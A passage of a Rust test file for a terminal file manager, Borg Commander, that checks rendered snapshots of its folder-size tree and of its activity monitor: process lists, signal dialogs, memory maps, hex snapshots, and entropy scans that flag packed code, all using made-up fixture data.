        ("/workspace/project/src", 1_000_000, 110, false),
    ]
    .into_iter()
    .map(|(path, bytes, files, partial)| {
        let path = PathBuf::from(path);
        let mut e = entry(path.file_name().unwrap().to_str().unwrap(), EntryKind::Dir, bytes, RECENT, false);
        e.source = Some(path);
        let folders = match e.identity().to_str().unwrap() {
            "/workspace/project" => 6,
            "/workspace/project/target" => 3,
            "/workspace/project/target/debug" => 1,
            _ => 0,
        };
        e.usage = Some(borg_vfs::FolderUsage {
            files,
            folders,
            partial,
            measured: at(RECENT),
            direct_files: if e.identity().ends_with("debug") { 18_000 } else { 0 },
            direct_bytes: if e.identity().ends_with("debug") { 1_100_000_000 } else { 0 },
            ..Default::default()
        });
        e
    })
    .collect();
    stage.state.panels[0].open_results(
        ResultSource::Search {
            request: SearchRequest {
                typos: false,
                skip: None,
                root: "/workspace/project".into(),
                query: "*".into(),
                hidden: true,
                options: SearchOptions { kind: SearchKind::FolderTree, ..Default::default() },
            },
            progress: Box::new(SearchProgress {
                measured: at(RECENT),
                visited: 84_422,
                errors: 1,
                ..Default::default()
            }),
        },
        entries,
        80,
    );
    stage.state.panels[0].set_sort(Sort { key: SortKey::Size, reverse: true });
    stage.state.panels[0].move_by(1);
    stage.send(key(KeyCode::Right));
    Ok(stage)
}

#[test]
fn size_tree_fresh_cached_filtered_and_narrow() -> Result<()> {
    let mut stage = size_tree_stage()?;
    let buffer = stage.render(stage.started)?;
    check("size_tree", &stage, buffer)?;
    stage.state.panels[0].cache_observations();
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Right));
    stage.send(key(KeyCode::Insert)).send(key(KeyCode::Left)).send(key(KeyCode::Left));
    let buffer = stage.render(stage.started)?;
    check("size_tree_cached", &stage, buffer)?;
    stage.state.panels[0].filter_results("deps".into(), false);
    let buffer = stage.render(stage.started)?;
    check("size_tree_filtered", &stage, buffer)?;
    stage.state.panels[0].filter_results(String::new(), false);
    stage.send(Msg::Resize { cols: 44, rows: 12 });
    let buffer = stage.render(stage.started)?;
    check("size_tree_narrow", &stage, buffer)?;
    for (cols, rows) in [(0, 0), (1, 1), (8, 4), (20, 6), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn size_tree_arrows_and_column_headers_share_mouse_geometry() -> Result<()> {
    use borg_core::{Pointer, Side, SortKey};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = size_tree_stage()?;
    let buffer = stage.render(stage.started)?;
    let row = (0..buffer.area.height)
        .find(|&y| (0..buffer.area.width).any(|x| buffer[(x, y)].symbol() == "▾" && x > 4))
        .unwrap();
    let column = (3..buffer.area.width).find(|&x| buffer[(x, row)].symbol() == "▾").unwrap();
    let event =
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE };
    let message = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
    assert!(matches!(message, Msg::Pointer(Pointer::TreeNode { side: Side::Left, index: 1 })));
    stage.send(message);
    assert_eq!(stage.state.panels[0].len(), 4);
    let row =
        (0..buffer.area.height).find(|&y| (0..buffer.area.width).any(|x| buffer[(x, y)].symbol() == "↓")).unwrap();
    let column = (0..buffer.area.width).find(|&x| buffer[(x, row)].symbol() == "↓").unwrap();
    let message =
        borg_ui::mouse_input(&stage.state, MouseEvent { column, row, ..event }, false, stage.started).unwrap();
    assert!(matches!(message, Msg::Pointer(Pointer::ResultSort { side: Side::Left, key: SortKey::Size })));
    Ok(())
}

#[test]
fn size_tree_loading_and_cached_folder_listing() -> Result<()> {
    use borg_core::{ListingMode, Panel, ResultSource, SearchProgress, Side};
    let mut stage = size_tree_stage()?;
    let mut root = stage.state.panels[0]
        .entries()
        .iter()
        .find(|e| e.identity() == std::path::Path::new("/workspace/project"))
        .unwrap()
        .clone();
    root.usage = None;
    let ResultSource::Search { request, .. } = stage.state.panels[0].results.as_ref().unwrap().source.clone() else {
        unreachable!()
    };
    stage.state.panels[0].open_results(
        ResultSource::Search { request, progress: Box::new(SearchProgress { visited: 100, ..Default::default() }) },
        vec![root],
        81,
    );
    stage.state.panels[0].begin_search(81);
    let buffer = stage.render(stage.started)?;
    check("size_tree_loading", &stage, buffer)?;
    let mut entries = project();
    entries[0].size = 2_000_000;
    entries[0].usage = Some(borg_vfs::FolderUsage {
        files: 120,
        folders: 8,
        cached: true,
        measured: at(RECENT),
        ..Default::default()
    });
    stage.state.panels[0] = Panel::new("/home/me/projects/borg".into(), 20, ListingMode::Full, Default::default());
    let generation = stage.state.panels[0].generation();
    stage.send(Msg::Batch { side: Side::Left, generation, entries });
    stage.send(Msg::Listed { side: Side::Left, generation, error: None });
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    check("folder_sizes_cached_listing", &stage, buffer)
}

/// How long the made-up system of the activity snapshots has been up.
const UPTIME: Duration = Duration::from_secs(3 * 86_400 + 4 * 3_600 + 12 * 60 + 9);

fn activity_stage() -> Result<Stage> {
    activity_stage_with(GridSize { cols: 132, rows: 34 }, |sample| sample)
}

/// The activity monitor at `size`, with each made-up sample passed through `system` first.
fn activity_stage_with(
    size: GridSize,
    system: impl Fn(borg_core::SystemSample) -> borg_core::SystemSample,
) -> Result<Stage> {
    use borg_core::{
        ActivityData, ActivityRequest, DiskActivity, LoadAverage, ProcessInfo, ProcessKey, SystemSample, Threads,
    };
    let mut stage = stage(size, Motion::STILL)?;
    let theme = stage.state.appearance.choices().iter().position(|c| c.id == "neon").unwrap();
    stage.state.appearance.select(theme, stage.started, Duration::ZERO);
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('m'), KeyModifiers::ALT)));
    let base = [
        (410, "compiler", 2_600_000_000, 32000, None),
        (411, "language-server", 812_000_000, 8400, Some(410)),
        (412, "database", 644_000_000, 1100, None),
        (413, "borg", 42_000_000, 120, None),
        (414, "shell", 8_000_000, 0, Some(413)),
    ];
    for tick in 0..10 {
        let id = stage.state.activity.pending.as_ref().unwrap().0;
        let processes = base
            .iter()
            .map(|&(pid, name, ram, cpu, parent)| ProcessInfo {
                key: ProcessKey { pid, start: 100 },
                name: name.into(),
                parent,
                executable: Some(format!("/usr/local/bin/{name}").into()),
                resident: Some(ram + tick * 8_000_000),
                virtual_bytes: Some(ram * 3),
                cpu: Some(cpu),
                read: Some(1_200_000),
                written: Some(64_000),
                protection: None,
                nice: Some(if name == "database" { 5 } else { 0 }),
                stopped: false,
            })
            .collect();
        stage.send(Msg::Activity {
            id,
            result: Ok(ActivityData::Sample(system(SystemSample {
                processes,
                total: 32_000_000_000,
                used: 18_000_000_000,
                swap_total: 4_000_000_000,
                swap_used: 256_000_000,
                cpu: vec![7500, 4400, 2100, 1200],
                administrator: false,
                own: Some(413),
                disk: Some(DiskActivity { read: 12_400_000, written: 3_100_000, busy: Some(1_400) }),
                load: Some(LoadAverage { one: 214, five: 187, fifteen: 120 }),
                uptime: Some(UPTIME),
                threads: Some(Threads { total: 412, running: 3 }),
            }))),
        });
        if tick < 9 {
            let next = stage.state.activity.pending.as_ref().map(|p| p.0).unwrap_or(id + 1);
            stage.state.activity.pending = Some((next, ActivityRequest::Sample));
        }
    }
    Ok(stage)
}

#[test]
fn activity_hides_idle_processes_and_says_how_many() -> Result<()> {
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Char('c'))).send(key(KeyCode::Char('h')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 idle hidden")?;
    ensure_text(&buffer, "H Show idle")?;
    check("activity_idle_hidden", &stage, buffer)?;
    stage.send(key(KeyCode::Char('/'))).send(key(KeyCode::Char('s'))).send(key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 of 5")?;
    check("activity_idle_hidden_filtered", &stage, buffer)
}

#[test]
fn activity_signal_dialog_lists_signals_and_priority_steps() -> Result<()> {
    use borg_core::{ActivityRequest, ProcessControl, ProcessSignal};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Char('k')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Signal or priority")?;
    ensure_text(&buffer, "nice 0 to 5")?;
    check("activity_signal_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Char('k')));
    assert!(stage.state.overlay.is_none());
    assert!(matches!(
        stage.state.activity.pending,
        Some((_, ActivityRequest::Control { control: ProcessControl::Signal(ProcessSignal::Kill), admin: false, .. }))
    ));
    Ok(())
}

#[test]
fn entropy_scan_ranks_packed_code_first_and_details_the_selected_hit() -> Result<()> {
    use borg_core::{EntropyHit, EntropyReport, HitKind, MemoryRegion, ProcessKey};
    use borg_view::entropy::{Entropy, Tally};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Char('e')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "All memory of all processes")?;
    check("entropy_scan_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Char('c')));
    let id = stage.state.activity.entropy.as_ref().unwrap().id;

    let dense = Entropy::of(&(0..=255u8).cycle().take(4096).collect::<Vec<_>>());
    let hit = |pid: u32, name: &str, region: MemoryRegion, high: u32, highest: Entropy| EntropyHit {
        process: ProcessKey { pid, start: 100 },
        name: name.into(),
        kind: HitKind::of(&region),
        tally: Tally { blocks: 40, high, highest, first_high: Some(region.start + 0x3000) },
        region,
    };
    let region = |start: u64, size: u64, permissions: &str, name: &str, path: Option<&str>| MemoryRegion {
        start,
        end: start + size,
        permissions: permissions.into(),
        name: path.map_or_else(|| name.into(), |path| format!("{name} · {path}")),
        path: path.map(String::from),
        dirty: Some(if permissions.contains('w') { 4096 } else { 0 }),
        ..Default::default()
    };
    let hits = vec![
        hit(412, "database", region(0x7f10_0000, 0x10_0000, "rw-", "MALLOC_LARGE", None), 31, dense),
        hit(
            411,
            "language-server",
            region(0x1_0000_0000, 0x80_0000, "r-x", "__TEXT", Some("/usr/local/bin/language-server")),
            3,
            Entropy::HIGH,
        ),
        hit(
            410,
            "compiler",
            region(0x1_2000_0000, 0x40_0000, "r-x", "__TEXT", Some("/usr/local/bin/compiler")),
            38,
            dense,
        ),
        hit(
            410,
            "compiler",
            region(0x2_0000_0000, 0x20_0000, "r--", "mapped file", Some("/usr/local/share/compiler/fonts.pak")),
            40,
            dense,
        ),
    ];
    let first = EntropyReport { hits, scanned: 3, ..Default::default() };
    stage.send(Msg::EntropyScan { id, found: Ok(first), done: false });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "scanning · Ctrl-C stop · 3 of 5 processes · 4 hits")?;
    ensure_text(&buffer, "Most of this code is as dense")?;
    check("entropy_scan_running", &stage, buffer)?;

    let shell = ProcessKey { pid: 414, start: 100 };
    let last = EntropyReport {
        scanned: 0,
        unreadable: vec![shell],
        remaining: vec![ProcessKey { pid: 413, start: 100 }],
        ..Default::default()
    };
    stage.send(Msg::EntropyScan { id, found: Ok(last), done: true });
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 unreadable · 0 protected · 1 not reached")?;
    ensure_text(&buffer, "N Continue")?;
    ensure_text(&buffer, "A Administrator")?;
    check("entropy_scan_results", &stage, buffer)?;
    Ok(())
}

#[test]
fn activity_process_memory_map_snapshots_and_permissions() -> Result<()> {
    use borg_core::{ActivityData, ActivityPage, ActivityRequest, MemoryRegion, MemorySnapshot};
    let mut stage = activity_stage()?;
    let buffer = stage.render(stage.started)?;
    let event = crossterm::event::MouseEvent {
        column: 2,
        row: 0,
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
        modifiers: KeyModifiers::NONE,
    };
    let msg = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
    assert!(matches!(
        msg,
        Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::OpenMenuBar) | borg_core::Pointer::Menu(_))
    ));
    check("activity_processes", &stage, buffer)?;
    stage.send(key(KeyCode::Char('/'))).send(key(KeyCode::Char('o')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Esc clear")?;
    check("activity_filter_typing", &stage, buffer)?;
    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "/ edit")?;
    check("activity_filter_applied", &stage, buffer)?;
    stage.send(key(KeyCode::Char('/'))).send(key(KeyCode::Esc));
    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    check("activity_memory", &stage, buffer)?;
    let neon = stage.state.appearance.current();
    let ember = stage.state.appearance.choices().iter().position(|c| c.id == "ember").unwrap();
    stage.state.appearance.select(ember, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("activity_memory_ember", &stage, buffer)?;
    stage.state.appearance.select(neon, stage.started, Duration::ZERO);
    stage.send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100040000,
        permissions: "rw-".into(),
        name: "Heap · application buffers".into(),
        resident: Some(163840),
        private: Some(163840),
        shared: Some(0),
        swap: Some(0),
        ..Default::default()
    };
    let mapped =
        |start: u64, size: u64, permissions: &str, kind: &str, path: Option<&str>, resident, dirty| MemoryRegion {
            start,
            end: start + size,
            permissions: permissions.into(),
            name: path.map_or(kind.into(), |p| format!("{kind} · {p}")),
            resident: Some(resident),
            swap: Some(0),
            dirty: Some(dirty),
            path: path.map(Into::into),
            ..Default::default()
        };
    let libsystem = Some("/usr/lib/libSystem.B.dylib");
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Regions(vec![
            region.clone(),
            mapped(0x100040000, 0x400000, "rw-", "MALLOC_SMALL · DefaultMallocZone", None, 98304, 65536),
            mapped(0x100440000, 0x40000, "r-x", "__TEXT", Some("/usr/local/bin/compiler"), 131072, 0),
            mapped(0x100480000, 0x8000, "rw-", "__DATA", Some("/usr/local/bin/compiler"), 32768, 16384),
            mapped(0x16f000000, 0x800000, "rw-", "Stack · thread 0", None, 131072, 131072),
            mapped(0x16f800000, 0x4000, "---", "STACK GUARD · stack guard for thread 1", None, 0, 0),
            mapped(0x180000000, 0x400000, "r-x", "__TEXT", libsystem, 2097152, 0),
            mapped(0x180400000, 0x10000, "rw-", "__DATA", libsystem, 65536, 16384),
            mapped(0x180500000, 0x80000, "r-x", "__TEXT", Some("/usr/lib/libobjc.A.dylib"), 524288, 0),
            mapped(0x190000000, 0x40000000, "r--", "mapped file", Some("/System/Library/Fonts/SFNS.ttf"), 1048576, 0),
        ])),
    });
    let buffer = stage.render(stage.started)?;
    check("activity_map", &stage, buffer)?;
    let neon = stage.state.appearance.current();
    let classic = stage.state.appearance.choices().iter().position(|c| c.id == "classic").unwrap();
    stage.state.appearance.select(classic, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("activity_map_classic", &stage, buffer)?;
    stage.state.appearance.select(neon, stage.started, Duration::ZERO);
    for code in [KeyCode::Down, KeyCode::Down, KeyCode::Right] {
        stage.send(key(code));
    }
    let buffer = stage.render(stage.started)?;
    check("activity_map_libraries", &stage, buffer)?;
    for code in [KeyCode::Left, KeyCode::Left, KeyCode::Home] {
        stage.send(key(code));
    }
    stage.send(key(KeyCode::Enter));
    stage.send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let bytes = b"Borg Commander\0user preferences\0theme=neon\n".repeat(16);
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Snapshot(MemorySnapshot {
            process,
            address: region.start,
            bytes: bytes.clone(),
            captured: 123,
        })),
    });
    let buffer = stage.render(stage.started)?;
    check("activity_hex", &stage, buffer)?;
    stage.send(key(KeyCode::Char('h')));
    let buffer = stage.render(stage.started)?;
    check("activity_text", &stage, buffer)?;
    stage.send(key(KeyCode::Char('h'))).send(key(KeyCode::Char('r')));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let mut changed = bytes;
    changed[5..14].copy_from_slice(b"Changed!!");
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Snapshot(MemorySnapshot {
            process,
            address: region.start,
            bytes: changed,
            captured: 124,
        })),
    });
    stage.send(key(KeyCode::Char('d')));
    let buffer = stage.render(stage.started)?;
    check("activity_diff", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    stage.state.activity.pending = Some((100, ActivityRequest::Regions { process, admin: false }));
    stage.send(Msg::Activity { id: 100, result: Err("Process protected by macOS".into()) });
    let buffer = stage.render(stage.started)?;
    check("activity_protected", &stage, buffer)?;
    for page in [ActivityPage::Processes, ActivityPage::Memory, ActivityPage::Regions, ActivityPage::Snapshot] {
        stage.state.activity.page = page;
        for (cols, rows) in [(0, 0), (1, 1), (12, 6), (44, 14), (193, 40)] {
            stage.send(Msg::Resize { cols, rows });
            stage.render(stage.started)?;
        }
    }
    Ok(())
}

#[test]
fn memory_macos_protects_is_marked_explained_and_offers_no_administrator() -> Result<()> {
    use borg_core::{ActivityData, ActivityRequest, MemoryProtection, MemoryRegion};
    let mut stage = activity_stage()?;
    let process = stage.state.activity.selected.unwrap();
    for p in stage.state.activity.sample.processes.iter_mut().filter(|p| p.key == process) {
        p.protection = Some(MemoryProtection::HardenedRuntime);
    }
    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Memory protected · Hardened Runtime")?;
    check("activity_memory_protected", &stage, buffer)?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100040000,
        permissions: "rw-".into(),
        name: "Heap · application buffers".into(),
        resident: Some(163840),
        ..Default::default()
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Regions(vec![region])) });
    stage.send(key(KeyCode::Enter)).send(key(KeyCode::Enter));
    let (id, request) = stage.state.activity.pending.clone().unwrap();
    anyhow::ensure!(matches!(request, ActivityRequest::Capture { .. }), "{request:?}");
    stage.send(Msg::Activity { id, result: Err("Cannot inspect this process: macOS protects its memory".into()) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "macOS protects this process's memory")?;
    ensure_text(&buffer, "Hardened Runtime")?;
    anyhow::ensure!(!describe(&buffer).contains("A Administrator"), "{}", describe(&buffer));
    check("activity_memory_protected_preview", &stage, buffer)?;
    Ok(())
}

/// Bytes as varied as `bits` bits each, near enough: `2^bits` values taken in turn.
fn entropy_of(bits: u32) -> Option<borg_view::entropy::Entropy> {
    let values: Vec<u8> = (0..1u32 << bits).map(|value| value as u8).collect();
    Some(borg_view::entropy::Entropy::of(&values))
}

#[test]
fn activity_page_map_shows_what_each_page_of_a_region_holds() -> Result<()> {
    use borg_core::{ActivityData, ActivityRequest, CensusPage, MemoryCensus, MemoryRegion, PageClass};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100000000 + 64 * 4096,
        permissions: "rw-".into(),
        name: "Heap · application buffers".into(),
        ..Default::default()
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Regions(vec![region.clone()])) });
    stage.send(key(KeyCode::Char('m'))).send(key(KeyCode::Enter)).send(key(KeyCode::Enter));
    let Some((id, ActivityRequest::Census { .. })) = stage.state.activity.pending.clone() else {
        panic!("the map should ask for a census")
    };
    let runs = [
        (PageClass::Pointers, 8, entropy_of(5)),
        (PageClass::Text, 12, entropy_of(4)),
        (PageClass::Wide, 4, entropy_of(4)),
        (PageClass::Zero, 16, entropy_of(0)),
        (PageClass::Dense, 4, entropy_of(8)),
        (PageClass::Data, 12, entropy_of(6)),
        (PageClass::Filler, 4, entropy_of(0)),
        (PageClass::Absent, 4, None),
    ];
    let pages = runs
        .iter()
        .flat_map(|&(class, count, entropy)| std::iter::repeat_n(CensusPage { class, entropy }, count))
        .collect();
    let census =
        MemoryCensus { process, start: region.start, end: region.end, page: 4096, stride: 1, pages, residency: true };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Census(census)) });
    for _ in 0..10 {
        stage.send(key(KeyCode::Right));
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "0x10000a000 · text · 4 bits per byte")?;
    ensure_text(&buffer, "high entropy 6%")?;
    ensure_text(&buffer, "media, archives and keys")?;
    ensure_text(&buffer, "highest 8 bits per byte")?;
    check("activity_page_map", &stage, buffer)?;
    let classic = stage.state.appearance.choices().iter().position(|c| c.id == "classic").unwrap();
    stage.state.appearance.select(classic, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("activity_page_map_classic", &stage, buffer)?;
    for (cols, rows) in [(0, 0), (1, 1), (12, 6), (44, 14), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn activity_page_map_marks_packed_code_whatever_its_kind() -> Result<()> {
    use borg_core::{ActivityData, ActivityRequest, CensusPage, MemoryCensus, MemoryRegion, PageClass};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Enter));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    let process = stage.state.activity.selected.unwrap();
    let region = MemoryRegion {
        start: 0x100000000,
        end: 0x100000000 + 64 * 4096,
        permissions: "r-x".into(),
        name: "/opt/tool/bin/tool".into(),
        ..Default::default()
    };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Regions(vec![region.clone()])) });
    stage.send(key(KeyCode::Char('m'))).send(key(KeyCode::Enter)).send(key(KeyCode::Enter));
    let Some((id, ActivityRequest::Census { .. })) = stage.state.activity.pending.clone() else {
        panic!("the map should ask for a census")
    };
    let runs = [
        (PageClass::Code, 24, entropy_of(6)),
        (PageClass::Code, 28, Some(borg_view::entropy::Entropy::of(&(0..=255).collect::<Vec<u8>>()))),
        (PageClass::Zero, 8, entropy_of(0)),
        (PageClass::Absent, 4, None),
    ];
    let pages = runs
        .iter()
        .flat_map(|&(class, count, entropy)| std::iter::repeat_n(CensusPage { class, entropy }, count))
        .collect();
    let census =
        MemoryCensus { process, start: region.start, end: region.end, page: 4096, stride: 1, pages, residency: true };
    stage.send(Msg::Activity { id, result: Ok(ActivityData::Census(census)) });
    for _ in 0..30 {
        stage.send(key(KeyCode::Right));
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "0x10001e000 · code · 8 bits per byte")?;
    ensure_text(&buffer, "high entropy 44%")?;
    check("activity_page_map_packed_code", &stage, buffer)
}

#[test]
fn activity_files_tabs_and_scrolled_regions_keep_selection_visible() -> Result<()> {
    use borg_core::{ActivityData, MemoryRegion, Pointer, ProcessFile, ProcessFiles};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = activity_stage()?;
    stage.send(key(KeyCode::Char('2')));
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Files(ProcessFiles {
            entries: vec![
                ProcessFile {
                    descriptor: "3".into(),
                    access: "rw".into(),
                    kind: "REG".into(),
                    name: "/workspace/demo/session.log".into(),
                    size: Some(8192),
                    offset: Some(512),
                },
                ProcessFile {
                    descriptor: "4".into(),
                    access: "rw".into(),
                    kind: "IPv4".into(),
                    name: "127.0.0.1:8080 (LISTEN)".into(),
                    size: None,
                    offset: None,
                },
                ProcessFile {
                    descriptor: "cwd".into(),
                    access: String::new(),
                    kind: "DIR".into(),
                    name: "/workspace/demo".into(),
                    size: None,
                    offset: None,
                },
            ],
            skipped: 0,
        })),
    });
    let buffer = stage.render(stage.started)?;
    check("activity_files", &stage, buffer)?;
    let path = std::path::PathBuf::from("/workspace/demo/session.log");
    let log = "09:00:01 session started\n09:00:02 listening on 127.0.0.1:8080\n09:00:07 GET /status 200\n";
    let pager = borg_view::Pager::for_path(std::sync::Arc::new(log.as_bytes().to_vec()), &path, 60, 20)?;
    stage.send(Msg::Peeked(borg_core::Peeked {
        aside: borg_core::Aside::OpenFile,
        path,
        at: None,
        peek: borg_core::Peek::Text(pager),
    }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "09:00:01 session started")?;
    ensure_text(&buffer, "F3 View")?;
    check("activity_file_preview", &stage, buffer)?;
    let shot = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let (column, row) = shot.find("1 Memory").unwrap();
    let event =
        MouseEvent { column, row, kind: MouseEventKind::Down(MouseButton::Left), modifiers: KeyModifiers::NONE };
    let msg = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
    stage.send(msg);
    let id = stage.state.activity.pending.as_ref().unwrap().0;
    stage.send(Msg::Activity {
        id,
        result: Ok(ActivityData::Regions(
            (0..60)
                .map(|i| MemoryRegion {
                    start: 0x1000 + i * 0x1000,
                    end: 0x2000 + i * 0x1000,
                    permissions: "rw-".into(),
                    name: format!("Heap allocation {i:03}"),
                    resident: Some(1024),
                    private: None,
                    shared: None,
                    swap: None,
                    ..Default::default()
                })
                .collect(),
        )),
    });
    stage.send(key(KeyCode::Char('g'))).send(key(KeyCode::End));
    let before = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let list_row = |shot: &Snapshot, name: &str| {
        shot.lines()
            .iter()
            .position(|line| line.chars().take(usize::from(shot.cols() / 2)).collect::<String>().contains(name))
            .unwrap()
    };
    let bottom = list_row(&before, "Heap allocation 059");
    stage.send(key(KeyCode::Up));
    let buffer = stage.render(stage.started)?;
    let after = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert_eq!(list_row(&after, "Heap allocation 058"), bottom - 1);
    check("activity_scrolled_regions", &stage, buffer)?;
    let (column, row) = after.find("Heap allocation 057").unwrap();
    let event =
        MouseEvent { column, row, kind: MouseEventKind::Down(MouseButton::Left), modifiers: KeyModifiers::NONE };
    let msg = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
    assert!(matches!(msg, Msg::Pointer(Pointer::ActivityRow { index: 57, .. })));
    stage.send(msg);
    assert_eq!(stage.state.activity.selected_region().unwrap().name, "Heap allocation 057");
    stage.send(key(KeyCode::Char('2')));
    assert_eq!(stage.state.activity.files[0].descriptor, "3");
    for (cols, rows) in [(0, 0), (1, 1), (12, 6), (44, 14)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

/// Made-up use for each of `count` cores, uneven so the bars differ.
fn busy_cores(count: u32) -> Vec<u32> {
    (0..count).map(|core| (core * 3_700 + 900) % 10_100).collect()
}

#[test]
fn activity_summary_shows_each_core_beside_memory_disks_load_and_uptime() -> Result<()> {
    let mut stage = activity_stage_with(GridSize { cols: 132, rows: 34 }, |sample| borg_core::SystemSample {
        cpu: busy_cores(16),
        ..sample
    })?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "16 ")?;
    ensure_text(&buffer, "13%, steady")?;
    ensure_text(&buffer, "Processes 5 ")?;
    ensure_text(&buffer, "Threads   412 · 3 running")?;
    ensure_text(&buffer, "Up        3 days, 4 hours")?;
    ensure_text(&buffer, "Disk      read 12M/s")?;
    ensure_text(&buffer, "          write 3.0M/s")?;
    anyhow::ensure!(!describe(&buffer).contains("waiting"), "the cores keep up");
    check("activity_summary_wide", &stage, buffer)?;
    stage.send(key(KeyCode::Char('s')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "│CPU 46.6% · RAM 17G/30G · Swap 244M/3.7G · 5 processes          ││CPU 46.6%")?;
    anyhow::ensure!(!describe(&buffer).contains("Threads"), "the summary is hidden");
    check("activity_summary_hidden", &stage, buffer)
}

#[test]
fn activity_summary_in_a_narrow_pane_stacks_its_figures_and_shows_cores_as_a_strip() -> Result<()> {
    let mut stage = activity_stage_with(GridSize { cols: 84, rows: 34 }, |sample| borg_core::SystemSample {
        cpu: busy_cores(16),
        disk: sample.disk.map(|disk| borg_core::DiskActivity { busy: None, ..disk }),
        threads: None,
        ..sample
    })?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Cores")?;
    ensure_text(&buffer, "Processes 5 ")?;
    anyhow::ensure!(!describe(&buffer).contains("Threads"), "a system that does not count threads");
    check("activity_summary_narrow", &stage, buffer)?;
    let mut stage = activity_stage_with(GridSize { cols: 84, rows: 34 }, |sample| borg_core::SystemSample {
        cpu: busy_cores(16),
        ..sample
    })?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Threads   412 · 3 running")?;
    ensure_text(&buffer, "Disk      read 12M/s · write 3.0M/s")?;
    Ok(())
}

/// More work than the cores can run fills the load bar in the notice color and says about how
/// many processes wait for a core, in a wide pane and a narrow one.
#[test]
fn activity_summary_flags_load_above_what_the_cores_can_run() -> Result<()> {
    let overloaded = |sample: borg_core::SystemSample| borg_core::SystemSample {
        cpu: busy_cores(16),
        load: Some(borg_core::LoadAverage { one: 2_214, five: 1_890, fifteen: 1_420 }),
        ..sample
    };
    let mut stage = activity_stage_with(GridSize { cols: 132, rows: 34 }, overloaded)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Load   ~7 waiting       ")?;
    ensure_text(&buffer, "138%, rising")?;
    check("activity_summary_overloaded", &stage, buffer)?;
    let mut stage = activity_stage_with(GridSize { cols: 84, rows: 40 }, overloaded)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Load       ~7 waiting   ")?;
    check("activity_summary_overloaded_narrow", &stage, buffer)?;
    let mut stage = activity_stage_with(GridSize { cols: 84, rows: 30 }, overloaded)?;
